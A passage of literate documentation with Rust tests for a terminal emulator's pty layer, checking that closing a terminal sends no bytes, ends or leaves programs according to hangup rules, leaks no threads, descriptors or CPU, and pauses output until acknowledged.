Closing never types into the terminal (D53): no newline, no end-of-input
character, nothing. A program reading from it sees the terminal closed (end
of file or an error), or keeps waiting; it never receives a line or a byte.

`RECORDER` is a Python program that puts the terminal in raw mode, so every
byte arrives as it is sent (an end-of-input character too), records every
read until one returns end-of-file or an error, and then waits; it ignores
hangup.

```rust
const RECORDER: &str = r#"
import os, signal, sys, termios, time, tty
signal.signal(signal.SIGHUP, signal.SIG_IGN)
rec = open(sys.argv[1], "a", buffering=1)
tty.setraw(0)
lflag = termios.tcgetattr(0)[3]
rec.write("raw icanon=%d echo=%d\n" % (bool(lflag & termios.ICANON), bool(lflag & termios.ECHO)))
sys.stdout.write("RC" + "-PID=%d;END" % os.getpid() + "X\r\n")
sys.stdout.flush()
while True:
    try:
        b = os.read(0, 1024)
    except OSError as e:
        rec.write("err:%d\n" % e.errno)
        break
    if not b:
        rec.write("eof\n")
        break
    rec.write("data:%s\n" % b.hex())
time.sleep(30)
"#;
```

`record_reads_across_close` runs `RECORDER` as the terminal's only program,
types "ab" as a control, closes the terminal, and returns what it read in
the 2 s after the close, and whether the recorder, which ignores hangup and
holds the terminal open, was still running when the drop returned.

```rust
fn record_reads_across_close() -> (Vec<String>, bool) {
    let script = temp("recorder.py");
    std::fs::write(&script, RECORDER).unwrap();
    let rec = temp("recorder-log");
    let (pty, rx) = spawn(&["/usr/bin/env", "python3", script.to_str().unwrap(), rec.to_str().unwrap()]);
    let pid = marker(&collect(&rx, "ENDX"), "RC-PID");
    pty.write(b"ab");
    let before = wait_for_text(&rec, &["data:6162"], 5);
    std::thread::sleep(Duration::from_millis(300));
    // Controls: the recorder runs, leads the session, is in the
    // foreground, ignores hangup, is in raw mode, and records typed bytes.
    assert!(!ended(pid));
    assert_eq!(session(pid), pid);
    assert_eq!(pgrp(pid), foreground_group(pid), "in the foreground");
    assert!(ignores_hangup(pid));
    assert!(before.contains("raw icanon=0 echo=0"), "{before:?}");
    assert!(before.lines().any(|l| l == "data:6162"), "control: typed bytes are recorded: {before:?}");
    let control_lines = before.lines().count();
    let closed = close(pty, pid, &[], &[]);
    let after = wait_for_text(&rec, &["eof", "err:"], 2);
    let _ = std::fs::remove_file(&script);
    let _ = std::fs::remove_file(&rec);
    (after.lines().skip(control_lines).map(str::to_string).collect(), closed.running_at_return.contains(&pid))
}
```

Closing sends no bytes, not even in raw mode, where an end-of-input
character would arrive as a byte, and the recorder's next read then returns
end-of-file or an error rather than blocking (D53: a program that keeps
running sees a closed terminal). This fails if closing writes anything to
the master, or the browser keeps a handle on the master open, so the
terminal never hangs up.

```rust
#[test]
fn dropping_sends_no_bytes_and_a_survivors_read_sees_the_terminal_closed() {
    let (after, returned_first) = record_reads_across_close();
    assert!(returned_first, "the drop returned only after the recorder had ended (dropping waited)");
    let typed: Vec<&String> = after.iter().filter(|l| l.starts_with("data:")).collect();
    assert!(typed.is_empty(), "closing sent bytes into the terminal (hex): {typed:?}; whole record after the close: {after:?}");
    assert!(
        after.iter().any(|l| l == "eof" || l.starts_with("err:")),
        "within 2 s of the close, a read should return end-of-file or an error instead of waiting: {after:?}"
    );
}
```

`foreground_job` starts a command line as a foreground job of an interactive
bash, which ignores hangup or not, and checks its controls: the job runs in
the session, in the foreground, as a job of its own, doesn't ignore hangup,
and leads its group or not, as asked.

```rust
fn foreground_job(
    line: &[u8],
    shell_ignores_hangup: bool,
    leader_alive: bool,
) -> (Pty, mpsc::Receiver<Vec<u8>>, i32, i32) {
    let (pty, rx, shell) = interactive_shell();
    if shell_ignores_hangup {
        pty.write(b"trap '' HUP; printf 'TR%s\\n' -SET\n");
        let _ = collect(&rx, "TR-SET");
    }
    pty.write(line);
    let out = collect(&rx, "ENDX");
    let fg = marker(&out, "FG-PID");
    let group = marker(&out, "PG");
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(ignores_hangup(shell), shell_ignores_hangup, "control: the shell's hangup disposition");
    assert!(!ended(fg));
    assert_eq!(session(fg), shell);
    assert_eq!(pgrp(fg), group);
    assert_ne!(group, pgrp(shell), "a job of its own");
    assert_eq!(group, foreground_group(fg), "in the foreground");
    assert!(!ignores_hangup(fg));
    if leader_alive {
        assert_eq!(group, fg, "control: the job leads its own group");
    } else {
        assert_ne!(group, fg, "the job doesn't lead its group");
        assert!(
            stat(group).is_none_or(|s| s.0 == 'Z' || s.2 != group),
            "the group's leader has exited: {:?}",
            stat(group)
        );
    }
    (pty, rx, shell, fg)
}
```

A pipeline whose group leader has exited still ends, through the shell
passing on hangup to the job's group. This fails if the hangup doesn't reach
a group whose leader is gone.

```rust
#[test]
fn dropping_ends_a_pipeline_whose_group_leader_has_exited_through_the_shell_passing_on_hangup() {
    // The shell doesn't ignore hangup, so it passes the hangup on to the
    // job's group. `true` leads the pipeline's process group and exits at
    // once; perl stays in that group.
    let (pty, _rx, shell, fg) = foreground_job(
        b"true | perl -e '$SIG{HUP} = q(DEFAULT); printf(qq(FG%s=%d;PG=%d;END%s\\n), q(-PID), $$, getpgrp(), q(X)); sleep 30'\n",
        false,
        false,
    );
    close(pty, shell, &[shell, fg], &[])
        .assert(&format!("pipeline program {fg}, whose group leader had exited, of a shell not ignoring hangup"));
}
```

The foreground program of a shell that ignores hangup keeps running, and
sees the terminal closed: its waiting read returns end-of-file or an error,
and a write fails. This fails if closing signals the foreground job itself,
or leaves the terminal open.

```rust
#[test]
fn dropping_leaves_the_foreground_program_of_a_shell_that_ignores_hangup_running_on_a_closed_terminal() {
    // The shell ignores hangup, so it passes none on, and the browser
    // sends none: the foreground program, leading its own group and not
    // ignoring hangup, keeps running. It types a line it reads (a
    // control), then waits in a second read, and records how each read
    // and a write after the last one end.
    let rec = temp("fg-of-ignoring-shell");
    let line = format!(
        "perl -e '$SIG{{HUP}} = q(DEFAULT); $| = 1; open(R, q(>>), $ARGV[0]) or die; select((select(R), $| = 1)[0]); \
             printf(qq(FG%s=%d;PG=%d;END%s\\n), q(-PID), $$, getpgrp(), q(X)); \
             while (1) {{ $n = sysread(STDIN, $b, 256); if (!defined $n) {{ print R qq(read=err:), $!+0, qq(\\n); last }} \
             if ($n == 0) {{ print R qq(read=eof\\n); last }} print R qq(read=data\\n) }} \
             print R (defined syswrite(STDOUT, q(x)) ? qq(write=ok\\n) : qq(write=err:) . ($!+0) . qq(\\n)); sleep 30' {r}\n",
        r = rec.display()
    );
    let (pty, _rx, shell, fg) = foreground_job(line.as_bytes(), true, true);
    // Control: a typed line reaches its read, and it is waiting in the
    // next one.
    pty.write(b"ab\n");
    let before = wait_for_text(&rec, &["read=data"], 5);
    std::thread::sleep(Duration::from_millis(200));
    let before_now = std::fs::read_to_string(&rec).unwrap_or_default();
    assert_eq!(before_now, "read=data\n", "control: a typed line is read, and the next read waits: {before:?}");
    let closed = close(pty, shell, &[], &[shell, fg]);
    let got = std::fs::read_to_string(&rec).unwrap_or_default();
    let _ = std::fs::remove_file(&rec);
    closed.assert(&format!("foreground program {fg} of hangup-ignoring shell {shell}"));
    let after: Vec<&str> = got.lines().skip(1).collect();
    assert!(
        after.first().is_some_and(|l| *l == "read=eof" || l.starts_with("read=err:")),
        "the foreground program {fg} should see the terminal closed (its waiting read returns end-of-file or an error): {got:?}"
    );
    assert!(
        after.get(1).is_some_and(|l| l.starts_with("write=err:")),
        "the foreground program {fg} should see the terminal closed (a write fails): {got:?}"
    );
}
```

##### Nothing left behind

After closing, the browser holds no thread, no file handle and no CPU on
behalf of the terminal (D53), even while a detached program from it keeps
running; that program's writes to the terminal fail.

Threads, descriptors and CPU time are counted for the whole process, so the
test re-runs itself, alone, in a child process of the test binary, where no
other test's threads run. It finds itself by its own name, built from
`module_path!()` without the crate's name (`viewer::tests::…`), so the name
must stay as it is.

The test reads as its steps: a warm-up gives the baseline, `CYCLES`
terminals are opened and closed, each leaving a detached survivor, and then
the counts, the idle CPU and the survivors' writes are judged. It fails if
threads or descriptors grow with the closes, if a survivor's writes to its
closed terminal still succeed, or if the process uses more than 0.1 s of CPU
in 1.5 s with no terminal open.

```rust
#[test]
fn closing_terminals_leaves_no_threads_files_or_cpu_behind() {
    // Counts of threads, descriptors and CPU are per process, so this
    // runs alone in a child process of this test binary, where no other
    // test's threads run.
    const CHILD: &str = "PTY_TEST_RESOURCES_CHILD";
    if std::env::var_os(CHILD).is_none() {
        let name = format!("{}::closing_terminals_leaves_no_threads_files_or_cpu_behind", module_path!().split_once("::").unwrap().1);
        run_alone_in_a_child_process(&name, CHILD);
        return;
    }

    let base = baseline_after_a_warm_up();
    let mut survivors = Survivors(Vec::new());
    let mut records = Vec::new();
    let mut after_each = Vec::new();
    for _ in 0..CYCLES {
        let (now, rec) = close_a_terminal_leaving_a_survivor(base, &mut survivors);
        after_each.push(now);
        records.push(rec);
    }
    // Idle CPU, with every survivor still running.
    std::thread::sleep(Duration::from_millis(300));
    let alive: Vec<i32> = survivors.0.iter().map(|s| s.0).filter(|&p| !ended(p)).collect();
    let (cpu, idle) = cpu_while_idle();
    let failed: Vec<String> = records.iter().map(|r| wait_for_text(r, &["write-failed"], 2)).collect();
    drop(survivors);
    for r in &records {
        let _ = std::fs::remove_file(r);
    }
    let last = *after_each.last().unwrap();
    eprintln!("baseline (threads, fds) {base:?}; after each close {after_each:?}; idle CPU {cpu:?} over {idle:?}");
    // Control: the survivors kept running (they were detached).
    assert_eq!(alive.len(), CYCLES, "control: every survivor still runs at the measurement");
    let problems = resource_problems(base, last, &after_each, &failed, cpu, idle);
    assert!(problems.is_empty(), "{}", problems.join("; "));
}
```

Five terminals are opened and closed.

```rust
const CYCLES: usize = 5;
```

`run_alone_in_a_child_process` runs the test `name` in a child process of
the test binary, with `child_var` set so the child does the work, and fails
if the child fails. Its control is that the child ran exactly that one test.

```rust
fn run_alone_in_a_child_process(name: &str, child_var: &str) {
    let out = std::process::Command::new(std::env::current_exe().unwrap())
        .args([name, "--exact", "--test-threads=1", "--nocapture"])
        .env(child_var, "1")
        .output()
        .unwrap();
    let text = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
    // Control: the child ran exactly this test.
    assert!(text.contains("1 passed") || text.contains("1 failed"), "the child didn't run the test: {text}");
    assert!(out.status.success(), "in the child process:\n{text}");
}
```

`baseline_after_a_warm_up` opens and closes one terminal, so one-time
set-up isn't counted, waits for it to settle, and returns the counts of
threads and descriptors.

```rust
fn baseline_after_a_warm_up() -> (usize, usize) {
    let (pty, _rx, shell) = interactive_shell();
    drop(pty);
    let deadline = Instant::now() + Duration::from_secs(3);
    while !ended(shell) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(50));
    }
    std::thread::sleep(Duration::from_millis(500));
    threads_and_fds()
}
```

`close_a_terminal_leaving_a_survivor` opens a terminal, starts in it a
disowned job that ignores hangup and writes to the terminal without pause,
recording each write that fails, and closes the terminal. The survivor is
added to `survivors` as soon as it is known, so it is killed however the
test ends. It returns the counts of threads and descriptors once they are
back at `base` (or after 2 s), and the survivor's record.

```rust
fn close_a_terminal_leaving_a_survivor(base: (usize, usize), survivors: &mut Survivors) -> ((usize, usize), std::path::PathBuf) {
    let (pty, rx, shell) = interactive_shell();
    let rec = temp("survivor");
    // A disowned job that ignores hangup and writes to the terminal
    // without pause, recording each write that fails.
    let cmd = format!(
        "bash -c 'trap \"\" HUP; printf \"SV%s=%s;END%s\\n\" -PID $$ X; \
             while :; do if ! printf \"%04096d\" 0 2>/dev/null; then echo write-failed >> {r}; sleep 1; fi; done' & disown\n",
        r = rec.display()
    );
    pty.write(cmd.as_bytes());
    let sv = marker(&collect(&rx, "ENDX"), "SV-PID");
    survivors.0.push((sv, shell));
    std::thread::sleep(Duration::from_millis(200));
    // Controls: the survivor runs in this terminal's session, isn't
    // in the shell's group, ignores hangup, and has written to the
    // terminal (its marker arrived).
    assert!(!ended(sv));
    assert_eq!(session(sv), shell);
    assert_ne!(pgrp(sv), pgrp(shell));
    assert!(ignores_hangup(sv));
    drop(pty);
    assert!(!ended(sv), "the drop returned only after the survivor {sv} had ended (dropping waited)");
    drop(rx);
    // Control that the hangup was sent: the shell ends.
    let deadline = Instant::now() + Duration::from_secs(3);
    while !ended(shell) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(50));
    }
    assert!(ended(shell), "control: the shell {shell} ends on close");
    // Settle: up to 2 s for counts to return to the baseline.
    let deadline = Instant::now() + Duration::from_secs(2);
    let mut now = threads_and_fds();
    while (now.0 > base.0 || now.1 > base.1) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(100));
        now = threads_and_fds();
    }
    (now, rec)
}
```

`cpu_while_idle` measures the process's CPU time over 1.5 s, and how long
the measurement took.

```rust
fn cpu_while_idle() -> (Duration, Duration) {
    let t0 = cpu_time();
    let w0 = Instant::now();
    std::thread::sleep(Duration::from_millis(1500));
    (cpu_time() - t0, w0.elapsed())
}
```

`resource_problems` judges the measurements: threads or descriptors that
grew by a close's worth over the baseline, survivors whose writes to the
closed terminal still succeed, and more than 0.1 s of CPU in 1.5 s while
nothing is open.

```rust
fn resource_problems(
    base: (usize, usize),
    last: (usize, usize),
    after_each: &[(usize, usize)],
    failed: &[String],
    cpu: Duration,
    idle: Duration,
) -> Vec<String> {
    let mut problems = Vec::new();
    if last.0 >= base.0 + CYCLES {
        problems.push(format!(
            "threads grew with the closes: baseline {}, after each close {:?}",
            base.0,
            after_each.iter().map(|c| c.0).collect::<Vec<_>>()
        ));
    }
    if last.1 >= base.1 + CYCLES {
        problems.push(format!(
            "file descriptors grew with the closes: baseline {}, after each close {:?}",
            base.1,
            after_each.iter().map(|c| c.1).collect::<Vec<_>>()
        ));
    }
    let still_writing = failed.iter().filter(|t| !t.contains("write-failed")).count();
    if still_writing > 0 {
        problems.push(format!("{still_writing} of {CYCLES} survivors' writes to the closed terminal still succeed"));
    }
    // At most 0.1 s of CPU in 1.5 s while nothing is open.
    if cpu > Duration::from_millis(100) {
        problems.push(format!("the process used {cpu:?} of CPU in {idle:?} with no terminal open"));
    }
    problems
}
```

`threads_and_fds` counts this process's threads and open descriptors. This
is the one place the two systems differ: Linux lists them under `/proc`, and
macOS reports them through `proc_pidinfo`.

```rust
#[cfg(target_os = "linux")]
fn threads_and_fds() -> (usize, usize) {
    let count = |d| std::fs::read_dir(d).map_or(0, |r| r.count());
    (count("/proc/self/task"), count("/proc/self/fd"))
}

#[cfg(target_os = "macos")]
fn threads_and_fds() -> (usize, usize) {
    let pid = std::process::id() as i32;
    let mut task: libc::proc_taskinfo = unsafe { std::mem::zeroed() };
    let size = std::mem::size_of::<libc::proc_taskinfo>() as i32;
    let got = unsafe { libc::proc_pidinfo(pid, libc::PROC_PIDTASKINFO, 0, (&mut task as *mut libc::proc_taskinfo).cast(), size) };
    assert_eq!(got, size, "proc_pidinfo(PROC_PIDTASKINFO)");
    // With no buffer, PROC_PIDLISTFDS returns the size the list needs, which
    // may allow for more than are open; a second call fills it and returns
    // the bytes used.
    let need = unsafe { libc::proc_pidinfo(pid, libc::PROC_PIDLISTFDS, 0, std::ptr::null_mut(), 0) };
    assert!(need > 0, "proc_pidinfo(PROC_PIDLISTFDS) size");
    let each = std::mem::size_of::<libc::proc_fdinfo>();
    let mut fds: Vec<libc::proc_fdinfo> = Vec::with_capacity(need as usize / each);
    let used = unsafe { libc::proc_pidinfo(pid, libc::PROC_PIDLISTFDS, 0, fds.as_mut_ptr().cast(), need) };
    assert!(used > 0, "proc_pidinfo(PROC_PIDLISTFDS)");
    (task.pti_threadnum as usize, used as usize / each)
}
```

`cpu_time` is this process's user and system CPU time, from `getrusage`.

```rust
fn cpu_time() -> Duration {
    let mut usage: libc::rusage = unsafe { std::mem::zeroed() };
    assert_eq!(unsafe { libc::getrusage(libc::RUSAGE_SELF, &mut usage) }, 0);
    let time = |t: libc::timeval| Duration::new(t.tv_sec as u64, t.tv_usec as u32 * 1000);
    time(usage.ru_utime) + time(usage.ru_stime)
}
```

`Survivors` holds the detached programs the test leaves running, each with
the session it was started in.

```rust
struct Survivors(Vec<(i32, i32)>);
```

Dropping `Survivors` kills the detached programs, and anything left in their
sessions, so they are gone however the test ends, a failed assertion
included.

```rust
impl Drop for Survivors {
    fn drop(&mut self) {
        for &(pid, sid) in &self.0 {
            unsafe { libc::kill(pid, libc::SIGKILL) };
            for p in in_session(sid) {
                unsafe { libc::kill(p, libc::SIGKILL) };
            }
        }
    }
}
```

#### The default shell, writes and flow control

The user's default shell starts and runs a command. This fails if
`shell_command` stops starting the default program when none is given.

```rust
#[test]
fn the_default_shell_starts() {
    let (pty, rx) = spawn_default();
    pty.write(b"echo default-$((1+1))\n");
    assert!(collect(&rx, "default-2").contains("default-2"));
}
```

`spawn_default` starts the user's default shell in an 80 by 24 terminal,
sending its output to a channel.

```rust
fn spawn_default() -> (Pty, mpsc::Receiver<Vec<u8>>) {
    let (tx, rx) = mpsc::channel();
    (Pty::spawn(Program::Account, 80, 24, move |b| { let _ = tx.send(b); }, |_| {}).unwrap(), rx)
}
```

A 200 KiB write to a program that isn't reading returns at once, since
writing only queues. It is checked by order, not by a time limit: the write
returned while the program, which reads nothing for 5 s and then ends, was
still running. A write to the terminal on the caller's thread would block
once the terminal's input queue is full, until the program ended and the
terminal hung up. This fails if `write` writes to the terminal on the
caller's thread.

```rust
#[test]
fn a_large_write_to_a_program_not_reading_returns_at_once() {
    let (pty, rx) = spawn(&["/bin/sh", "-c", "printf 'LW%s=%s;END%s\\n' -PID $$ X; exec sleep 5"]);
    let pid = marker(&collect(&rx, "ENDX"), "LW-PID");
    pty.write(&vec![b'a'; 200 * 1024]);
    assert!(!ended(pid), "the write returned only after the program {pid} had ended");
}
```

Output stops once more than `MAX_IN_FLIGHT` bytes (512 KiB) are in
flight, and not before; nothing more arrives until acknowledged, and more
arrives after. It is checked by order, with no time limit but the waits'
own deadlines, which end only a wait that has failed. The program writes
one byte over the limit and waits for a line; once all of it has arrived,
the reader is paused. The test then types the line, and the program writes
`end` and then, outside the terminal, `wrote` to a file of the test's. Once
the file says so, `end` is waiting in the terminal, and none of it, nor the
echo of the line, has arrived; after the acknowledgement it does, and then
the program's end is reported. This fails if the reader pauses early (the
limit's worth never arrives), doesn't wake on `ack` (`end` never arrives),
or the program's end is never reported once its output has been read. A
reader that doesn't pause at all delivers `end` as soon as it is written,
while the file is written only after that and seen by a poll, so it is
caught unless the reader thread is delayed past both;
`output_at_the_limit_does_not_pause` pins the limit itself.

The file, not the program's end, says that `end` was written, because the
end can't come before the output is read on macOS: a session leader's exit
waits there for its terminal's output to drain (XNU's `proc_exit` calls
`ttywait`), so a shell whose last output is held by a paused reader ends
only once the view has acknowledged enough for the reader to read it. On
Linux the end comes at once. Either way it is reported after the
acknowledgement, which is all this checks of it.

```rust
#[test]
fn output_pauses_until_acknowledged() {
    let (tx, rx) = mpsc::channel::<Vec<u8>>();
    let (exit_tx, exit_rx) = mpsc::channel();
    let wrote = temp("paused");
    let script = format!(
        "head -c {} /dev/zero | tr '\\0' a; read line; printf end; echo wrote > '{}'",
        MAX_IN_FLIGHT + 1,
        wrote.display()
    );
    let pty = Pty::spawn(Program::Run(&["/bin/sh", "-c", &script]), 80, 24, move |b| { let _ = tx.send(b); }, move |e| {
        let _ = exit_tx.send(e);
    })
    .unwrap();
    let mut first = 0;
    while first <= MAX_IN_FLIGHT {
        first += rx.recv_timeout(Duration::from_secs(10)).expect("the limit's worth and one more byte").len();
    }
    assert_eq!(first, MAX_IN_FLIGHT + 1, "only what the program wrote before waiting");
    pty.write(b"go\n");
    let control = wait_for_text(&wrote, &["wrote"], 10);
    let _ = std::fs::remove_file(&wrote);
    assert!(control.contains("wrote"), "control: the program wrote end");
    let held: Vec<Vec<u8>> = rx.try_iter().collect();
    assert!(held.is_empty(), "nothing more until acknowledged: {:?}", String::from_utf8_lossy(&held.concat()));
    pty.ack(first);
    let mut after = Vec::new();
    while !after.ends_with(b"end") {
        after.extend(rx.recv_timeout(Duration::from_secs(10)).expect("more after acknowledging"));
    }
    assert!(exit_rx.recv_timeout(Duration::from_secs(10)).is_ok(), "the program's end is reported once its output is read");
}
```

Exactly `MAX_IN_FLIGHT` bytes in flight is not over the limit, so output
that follows a pause still arrives unacknowledged. The program writes the
limit's worth, sleeps so that the reader takes it all before the rest
comes, and then writes `end`. This fails if the reader pauses at the limit
rather than over it.

```rust
#[test]
fn output_at_the_limit_does_not_pause() {
    let script = format!("head -c {MAX_IN_FLIGHT} /dev/zero | tr '\\0' a; sleep 0.5; printf end");
    let (_pty, rx) = spawn(&["/bin/sh", "-c", &script]);
    let out = collect(&rx, "end");
    assert_eq!(out.len(), MAX_IN_FLIGHT + 3, "the limit's worth and then end");
    assert!(out.ends_with("end"));
}
```

#### The master's handles

These tests call `open_pty_handles` and the handles' `read` and `write_all`
directly, to reach the errors that the shell tests above never meet. Some
need a descriptor that behaves as no terminal's master does on demand; for
those, `handles_on` opens a real terminal and points its master's descriptor
at another open file before opening the handles on it. Several of these
use Linux's own descriptors and errors, so they are Linux's alone.

```rust
#[cfg(target_os = "linux")]
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
```

`handles_on` opens the handles on a terminal's master whose descriptor now
refers to `fd`'s open file. The terminal itself is closed once the handles
are open; they keep their own duplicates.

```rust
#[cfg(target_os = "linux")]
fn handles_on(fd: &OwnedFd) -> std::io::Result<(PtyHandle, PtyHandle, PtyClosing)> {
    let pair = native_pty_system().openpty(size(80, 24)).unwrap();
    let master = pair.master.as_raw_fd().unwrap();
    assert_eq!(unsafe { libc::dup3(fd.as_raw_fd(), master, libc::O_CLOEXEC) }, master);
    open_pty_handles(&*pair.master)
}
```

`pipe` makes a pipe, its read end first.

```rust
#[cfg(target_os = "linux")]
fn pipe() -> (OwnedFd, OwnedFd) {
    let mut p = [0; 2];
    assert_eq!(unsafe { libc::pipe2(p.as_mut_ptr(), libc::O_CLOEXEC) }, 0);
    unsafe { (OwnedFd::from_raw_fd(p[0]), OwnedFd::from_raw_fd(p[1])) }
}
```

`read_within` reads once from `handle` on another thread, and gives up after
five seconds, so a read that never returns fails the test instead of hanging
it. The caller holds the `PtyClosing`, whose drop then ends the read.

```rust
#[cfg(target_os = "linux")]
fn read_within(mut handle: PtyHandle) -> Option<std::io::Result<usize>> {
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || { let _ = tx.send(handle.read(&mut [0; 64])); });
    rx.recv_timeout(Duration::from_secs(5)).ok()
}
```

Opening the handles leaves the master non-blocking, and still does when it
already was. This fails if the flag isn't set, or is set by clearing others
or by toggling it.

```rust
#[test]
fn opening_leaves_the_master_non_blocking_even_if_it_already_was() {
    let pair = native_pty_system().openpty(size(80, 24)).unwrap();
    let fd = pair.master.as_raw_fd().unwrap();
    for _ in 0..2 {
        let _handles = open_pty_handles(&*pair.master).unwrap();
        assert!(unsafe { libc::fcntl(fd, libc::F_GETFL) } & libc::O_NONBLOCK != 0);
    }
}
```

Only a failing `fcntl` fails the opening. A write-only descriptor, whose flags
are 1, opens. A descriptor whose flags can be read but not set, as with one
opened `O_PATH`, fails to open. These fail if the check mistakes a flag
value for the failure value, or misses a failure to set them.

```rust
#[cfg(target_os = "linux")]
#[test]
fn a_write_only_descriptor_opens() {
    let (_read, write) = pipe();
    assert_eq!(unsafe { libc::fcntl(write.as_raw_fd(), libc::F_GETFL) }, libc::O_WRONLY);
    assert!(handles_on(&write).is_ok());
}

#[cfg(target_os = "linux")]
#[test]
fn a_descriptor_whose_flags_cant_be_set_fails_to_open() {
    use std::os::unix::fs::OpenOptionsExt;
    let path: OwnedFd = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_PATH).open("/").unwrap().into();
    assert!(handles_on(&path).is_err());
}
```

A wait interrupted by a signal waits again. The test interrupts a read
waiting for output, again and again, with a signal whose handler does
nothing and is installed without `SA_RESTART`, then sends a byte, which the
terminal echoes. This fails if the interrupted wait returns its error.

```rust
#[cfg(target_os = "linux")]
#[test]
fn a_wait_interrupted_by_a_signal_waits_again() {
    use std::os::unix::thread::JoinHandleExt;
    extern "C" fn nothing(_: libc::c_int) {}
    let mut action: libc::sigaction = unsafe { std::mem::zeroed() };
    action.sa_sigaction = nothing as extern "C" fn(libc::c_int) as libc::sighandler_t;
    assert_eq!(unsafe { libc::sigaction(libc::SIGUSR1, &action, std::ptr::null_mut()) }, 0);
    let pair = native_pty_system().openpty(size(80, 24)).unwrap();
    let (mut reader, mut writer, _closing) = open_pty_handles(&*pair.master).unwrap();
    let (tx, rx) = mpsc::channel();
    let thread = std::thread::spawn(move || {
        let mut buf = [0; 16];
        let _ = tx.send(reader.read(&mut buf).map(|n| buf[..n].to_vec()));
    });
    for _ in 0..20 {
        unsafe { libc::pthread_kill(thread.as_pthread_t(), libc::SIGUSR1) };
        std::thread::sleep(Duration::from_millis(5));
    }
    writer.write_all(b"x").unwrap();
    assert_eq!(rx.recv_timeout(Duration::from_secs(5)).unwrap().unwrap(), b"x");
}
```

On a terminal nobody has open any more, the master reads as ended, with
`EIO`, and writing fails, though the write itself would go through. These
fail if `EIO` is returned as an error, or if a hangup goes unnoticed.

```rust
#[cfg(target_os = "linux")]
#[test]
fn a_terminal_nobody_has_open_reads_as_ended() {
    let pair = native_pty_system().openpty(size(80, 24)).unwrap();
    drop(pair.slave);
    let (mut reader, _writer, _closing) = open_pty_handles(&*pair.master).unwrap();
    assert_eq!(reader.read(&mut [0; 16]).unwrap(), 0);
}

#[cfg(target_os = "linux")]
#[test]
fn writing_to_a_terminal_nobody_has_open_fails() {
    let pair = native_pty_system().openpty(size(80, 24)).unwrap();
    drop(pair.slave);
    let (_reader, mut writer, _closing) = open_pty_handles(&*pair.master).unwrap();
    assert!(writer.write_all(b"x").is_err());
}
```

A read that would block on a descriptor that has hung up reads as ended. A
datagram socket shut down both ways is one: it reports a hangup, and its
read would block. This fails if that read is returned as an error, or waits
again for ever.

```rust
#[cfg(target_os = "linux")]
#[test]
fn a_read_that_would_block_after_a_hangup_reads_as_ended() {
    let (socket, _peer) = std::os::unix::net::UnixDatagram::pair().unwrap();
    socket.shutdown(std::net::Shutdown::Both).unwrap();
    let (reader, _writer, _closing) = handles_on(&socket.into()).unwrap();
    assert_eq!(read_within(reader).expect("the read returns").unwrap(), 0);
}
```

Any other read error is returned. Reading a pipe's write end, once its read
end is closed, reports an error when waited on and fails with `EBADF`. This
fails if that error is taken for end-of-file, or waited out for ever.

```rust
#[cfg(target_os = "linux")]
#[test]
fn another_read_error_is_returned() {
    let (read, write) = pipe();
    drop(read);
    let (reader, _writer, _closing) = handles_on(&write).unwrap();
    let error = read_within(reader).expect("the read returns").unwrap_err();
    assert_eq!(error.raw_os_error(), Some(libc::EBADF));
}
```

A write that would block is retried until it goes through. An `eventfd`
reports room to write while its count is below the largest, but refuses an
addition that would overflow it, so writing the largest addition to a count
of 1 would block until the count is read. This fails if the write that would
block is returned as an error.

```rust
#[cfg(target_os = "linux")]
#[test]
fn a_write_that_would_block_is_retried() {
    let counter = unsafe { OwnedFd::from_raw_fd(libc::eventfd(1, libc::EFD_NONBLOCK | libc::EFD_CLOEXEC)) };
    let (_reader, mut writer, _closing) = handles_on(&counter).unwrap();
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || { let _ = tx.send(writer.write_all(&(u64::MAX - 1).to_ne_bytes())); });
    std::thread::sleep(Duration::from_millis(200));
    let mut count = [0; 8];
    let read_count = |count: &mut [u8; 8]| unsafe { libc::read(counter.as_raw_fd(), count.as_mut_ptr().cast(), 8) };
    assert_eq!(read_count(&mut count), 8);
    assert_eq!(u64::from_ne_bytes(count), 1);
    rx.recv_timeout(Duration::from_secs(5)).unwrap().unwrap();
    assert_eq!(read_count(&mut count), 8);
    assert_eq!(u64::from_ne_bytes(count), u64::MAX - 1);
}
```

Any other write error is returned. Writing to `/dev/null` opened only for
reading fails with `EBADF`, though waiting on it reports room. This fails if
every write error is retried.

```rust
#[cfg(target_os = "linux")]
#[test]
fn another_write_error_is_returned() {
    let null: OwnedFd = std::fs::File::open("/dev/null").unwrap().into();
    let (_reader, mut writer, _closing) = handles_on(&null).unwrap();
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || { let _ = tx.send(writer.write_all(b"x")); });
    let error = rx.recv_timeout(Duration::from_secs(5)).expect("the write returns").unwrap_err();
    assert_eq!(error.raw_os_error(), Some(libc::EBADF));
}
```

## The terminal's session: tests

A session holds the shell's output until its page is ready; then the
output held is written, as one write, and nothing else: the page focuses
its terminal itself (VP-P7). After that, output is written straight away.
Each is sent as the page's own call, with the output as base64. A page
that is ready with nothing held is sent nothing. This fails if output is
lost, held after the page is ready, an empty write is sent, or a call is
not the page's.

```rust
#[test]
fn a_session_holds_output_until_its_page_is_ready() {
    let scripts = |v: Vec<ToPage>| v.iter().map(ToPage::script).collect::<Vec<_>>();
    let mut t = Terminal::new(None);
    assert!(t.output(b"ab".to_vec()).is_none());
    assert!(t.output(b"c".to_vec()).is_none());
    assert_eq!(scripts(t.message(TerminalMessage::Ready {})), ["window.mako.write('YWJj');"]);
    assert_eq!(t.output(b"d".to_vec()).map(|p| p.script()).as_deref(), Some("window.mako.write('ZA==');"));
    assert!(Terminal::new(None).message(TerminalMessage::Ready {}).is_empty());
}
```

A session whose shell couldn't start drops every message but the page's
being ready, a paste included, and tells the page nothing (VP-P7): not that
a paste went to the shell, since nothing took it. Control: the same pastes
to a session with a shell are answered, and a `paste-selection`, which
main answers, isn't. This fails if a paste with no shell
is answered, or the arm for no shell comes after the paste's.

```rust
#[test]
fn a_session_with_no_shell_drops_pastes_and_tells_the_page_nothing() {
    let paste = |data: &str, bracketed| TerminalMessage::Paste { data: data.into(), bracketed };
    let mut t = Terminal::new(None);
    for (data, bracketed) in [("ok", false), ("a\nb", true)] {
